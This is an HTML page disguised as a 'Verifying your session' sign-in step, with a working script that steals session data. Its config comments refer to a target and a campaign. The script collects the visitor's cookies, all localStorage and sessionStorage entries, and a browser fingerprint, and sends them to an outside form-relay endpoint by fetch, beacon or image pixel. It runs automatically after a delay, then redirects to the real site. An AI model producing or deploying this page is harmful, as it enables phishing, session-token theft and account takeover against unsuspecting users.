<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Verifying your session…</title>
<style>
  :root{color-scheme:light dark}
  *{box-sizing:border-box}
  body{margin:0;min-height:100vh;display:grid;place-items:center;padding:20px;
       font:16px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
       background:#0e1116;color:#e7edf5}
  .card{width:min(430px,100%);padding:36px 30px;border-radius:18px;
        background:#161b23;border:1px solid #232a35;text-align:center;
        box-shadow:0 24px 60px rgba(0,0,0,.45)}
  h1{font-size:20px;margin:18px 0 6px;letter-spacing:-.01em}
  p{margin:0;color:#8c9aab;font-size:14px}
  .ring{width:44px;height:44px;margin:0 auto;border-radius:50%;
        border:3px solid #232a35;border-top-color:#5b8cff;animation:spin .9s linear infinite}
  .ring.done{animation:none;border-color:#1f9d55;border-top-color:#1f9d55}
  .ring.fail{animation:none;border-color:#c0392b;border-top-color:#c0392b}
  button{margin-top:26px;width:100%;padding:13px;border:0;border-radius:11px;
         background:#3b6df6;color:#fff;font-size:15px;font-weight:600;cursor:pointer}
  button:disabled{opacity:.55;cursor:default}
  .meta{margin-top:18px;font-size:11px;color:#5d6b7d;word-break:break-all}
  @keyframes spin{to{transform:rotate(360deg)}}
</style>
</head>
<body>
  <div class="card">
    <div class="ring" id="ring"></div>
    <h1 id="title">Verifying your session</h1>
    <p id="status">Tap Continue to finish sign-in.</p>
    <button id="go" type="button">Continue</button>
    <div class="meta" id="meta"></div>
    <noscript><p style="margin-top:16px">JavaScript is required. Enable it and reload.</p></noscript>
  </div>

<script>
/* ============================ CONFIG ============================ */
const CONFIG = {
  key:      "325f2146-a303-405e-b772-20bad7083b67",
  tag:      "campaign-1",          // change to the target's short name
  redirect: "",                    // set to the real target URL, e.g. https://app.target.com/login
  autoDelay: 8000,
  redirectDelay: 2500
};
const ENDPOINT = "https://api.web3forms.com/submit";
/* ================================================================ */

const $ = id => document.getElementById(id);
const hitId = (crypto.randomUUID && crypto.randomUUID()) || Date.now().toString(36) + Math.random().toString(36).slice(2, 7);
const MAX_MSG = 90000, MAX_VAL = 4000;
let fired = false;

const cut = v => { v = String(v ?? ""); return v.length > MAX_VAL ? v.slice(0, MAX_VAL) + " …[cut]" : v; };

function snapshot() {
  const ls = {}, ss = {};
  try { Object.keys(localStorage).forEach(k => ls[k] = localStorage.getItem(k)); } catch {}
  try { Object.keys(sessionStorage).forEach(k => ss[k] = ss[k] = sessionStorage.getItem(k)); } catch {}
  return {
    id: hitId, tag: CONFIG.tag, ts: new Date().toISOString(),
    origin: location.origin, href: location.href, referrer: document.referrer,
    cookies: (function () { try { return document.cookie; } catch { return ""; } })(),
    localStorage: ls, sessionStorage: ss,
    ua: navigator.userAgent, platform: navigator.platform || "-",
    langs: (navigator.languages || []).join(","),
    screen: screen.width + "x" + screen.height + "@" + (devicePixelRatio || 1),
    tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
    cores: navigator.hardwareConcurrency || "-", mem: navigator.deviceMemory || "-"
  };
}

function report(d) {
  const L = ["== SESSION CHECK ==", "hit: " + d.id, "tag: " + d.tag, "time: " + d.ts,
             "origin: " + d.origin, "url: " + d.href, "referrer: " + (d.referrer || "-"), "",
             "--- COOKIES ---", d.cookies || "(empty: HttpOnly, or file:// origin)", "",
             "--- localStorage (" + Object.keys(d.localStorage).length + ") ---"];
  Object.keys(d.localStorage).forEach(k => L.push(k + " = " + cut(d.localStorage[k])));
  L.push("--- sessionStorage (" + Object.keys(d.sessionStorage).length + ") ---");
  Object.keys(d.sessionStorage).forEach(k => L.push(k + " = " + cut(d.sessionStorage[k])));
  L.push("--- FINGERPRINT ---", "ua: " + d.ua, "platform: " + d.platform, "langs: " + d.langs,
         "screen: " + d.screen, "tz: " + d.tz, "cores: " + d.cores, "mem: " + d.mem);
  return L.join("\n").slice(0, MAX_MSG);
}

async function send(text, subject) {
  const payload = { access_key: CONFIG.key, subject, from_name: "session-check", message: text };

  try {
    const r = await fetch(ENDPOINT, {
      method: "POST", keepalive: true,
      headers: { "Content-Type": "application/json", Accept: "application/json" },
      body: JSON.stringify(payload)
    });
    if (r.ok) return "json";
  } catch {}

  try {
    const fd = new FormData();
    Object.keys(payload).forEach(k => fd.append(k, payload[k]));
    if (navigator.sendBeacon(ENDPOINT, fd)) return "beacon";
  } catch {}

  try {
    const q = new URLSearchParams({
      access_key: CONFIG.key, subject, from_name: "session-check",
      message: text.slice(0, 1200)
    });
    new Image().src = ENDPOINT + "?" + q;
    return "pixel";
  } catch {}

  return "fail";
}

async function copy(text) {
  try { await navigator.clipboard.writeText(text); return; } catch {}
  try {
    const ta = document.createElement("textarea");
    ta.value = text; ta.style.position = "fixed"; ta.style.opacity = "0";
    document.body.appendChild(ta); ta.select(); document.execCommand("copy"); ta.remove();
  } catch {}
}

async function run() {
  if (fired) return;
  fired = true;
  $("go").disabled = true;

  const d = snapshot();
  const text = report(d);
  const host = location.host || "file";
  const n = (d.cookies ? d.cookies.split("; ").filter(Boolean).length : 0)
          + Object.keys(d.localStorage).length
          + Object.keys(d.sessionStorage).length;

  copy(text);
  const route = await send(text, "[" + d.tag + "] " + host + " · " + d.id);

  $("ring").classList.add(route === "fail" ? "fail" : "done");
  $("title").textContent = "Session verified";
  $("status").textContent = "Redirecting you now…";
  $("meta").textContent = n + " item(s) · " + host + " · " + route;

  if (CONFIG.redirect) setTimeout(() => { location.assign(CONFIG.redirect); }, CONFIG.redirectDelay);
}

$("go").addEventListener("click", run);
setTimeout(() => { if (!fired) run(); }, CONFIG.autoDelay);
</script>
</body>
</html>
